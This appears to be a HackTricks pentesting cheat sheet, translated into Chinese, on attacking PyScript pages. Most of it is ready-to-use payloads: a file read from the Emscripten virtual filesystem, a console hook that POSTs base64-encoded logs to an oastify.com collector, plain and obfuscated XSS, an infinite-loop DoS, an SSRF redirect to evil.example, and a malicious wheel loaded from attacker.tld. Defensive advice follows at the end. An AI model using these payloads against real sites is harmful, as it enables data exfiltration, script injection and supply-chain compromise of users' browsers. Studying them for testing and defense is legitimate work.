# PyScript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript 渗透测试指南

PyScript 是一个新框架，旨在将 Python 集成到 HTML 中，使其能够与 HTML 一起使用。本速查表将介绍如何将 PyScript 用于渗透测试。

### <span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>转储 / 从 Emscripten 虚拟内存文件系统中提取文件：

`CVE ID: CVE-2022-30286`。<sup>[[3]](#references)[[7]](#references)</sup>\
\
代码：

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Result:

![PyScript 渗透测试指南 - 转储 / 从 Emscripten 虚拟内存文件系统中提取文件：= fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Emscripten 虚拟内存文件系统的带外数据外泄（控制台监控）](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`。<sup>[[3]](#references)[[7]](#references)</sup>\
\
代码：

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Result:

![转储 / 从 Emscripten 虚拟内存文件系统中提取文件 - Emscripten 虚拟内存文件系统的带外数据外泄（控制台监控）：跨站脚本攻击……](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>跨站脚本攻击（普通）

Code:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Result:

![Emscripten 虚拟内存文件系统的带外数据外泄（控制台监控）- 跨站脚本攻击（普通）：跨站脚本攻击（Python 混淆）](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>跨站脚本攻击（Python 混淆）

Code:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Result:

![跨站脚本攻击（普通）- 跨站脚本攻击（Python 混淆）：print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>跨站脚本攻击（JavaScript 混淆）

Code:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Result:

![跨站脚本攻击（Python 混淆）- 跨站脚本攻击（JavaScript 混淆）：DoS 攻击（无限循环）](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS 攻击（无限循环）

Code:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Result:

![跨站脚本攻击（JavaScript 混淆）- DoS 攻击（无限循环）：……](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>新漏洞与技术（2023–2025）

### <span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>通过不受控制的重定向实施服务器端请求伪造（CVE-2025-50182）

`urllib3 >= 2.2.0, < 2.5.0`在与 Pyodide 的浏览器传输层一起使用时，会忽略 `redirect` 和 `retries` 请求参数。如果攻击者能够影响目标 URL，即使代码要求 urllib3 禁用重定向，也可能跟随跨域重定向，从而削弱 SSRF 防护。<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

对于 Node.js，请升级到 `urllib3 >= 2.5.0`；但在浏览器中不要依赖 urllib3 禁用重定向，应在发出请求前验证目标地址或将其加入允许列表。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>任意加载软件包与供应链攻击

PyScript 的 Pyodide 配置允许在 `packages` 中指定任意 wheel URL；如果攻击者能够修改或注入该配置，后续导入时便可能在受害者的浏览器中执行攻击者控制的 Python 代码。<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide 可以从任意 URL 安装纯 Python wheel，而无需为该软件包构建 WebAssembly 版本。<sup>[[6]](#references)</sup>此配置应由开发者控制，将允许列表限定为确切的软件包名称或 URL，并在构建或部署期间验证远程 wheel 的摘要。

### <span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>输出清理变更（2023 年及以后）

* 在旧示例使用的 2022.05.1 实现中，`print()`输出`text/plain`内容时不会进行 HTML 转义，因此容易受到 XSS 攻击。<sup>[[8]](#references)</sup>
* 当前的`display()`辅助函数默认**会转义 HTML**纯字符串；原始标记必须包装在`pyscript.HTML()`中。<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

对不可信输入使用`display()`，不要将不可信字符串传递给`HTML()`。<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>防御性最佳实践

* **保持软件包为最新版本** – 在 Node.js 中使用`urllib3 >= 2.5.0`，并单独审查浏览器重定向方面的假设。<sup>[[4]](#references)</sup>
* **限制软件包来源** – 将允许列表限定为 PyPI 名称或确切的可信 URL，并在构建或部署期间验证远程 wheel 的摘要。<sup>[[5]](#references)[[6]](#references)</sup>
* **强化内容安全策略** – 禁止内联 JavaScript（`script-src 'self' 'sha256-…'`），以免注入的`<script>`区块被执行。
* **禁止用户提供的`<py-script>` / `<script type="py">`标签** – 在服务器上清理 HTML，然后再将其回显给其他用户。
* **隔离工作线程** – 如果不需要从工作线程同步访问 DOM，请启用`sync_main_only`标志，以避免使用`SharedArrayBuffer`及其相关的 CORS 标头要求。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript 内置功能文档 – `display` 与 `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - 漏洞链利用的艺术（PyScript）](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3 安全公告 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript 配置文档 – packages 和 `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – 加载软件包](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 `pyscript.py` 实现](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
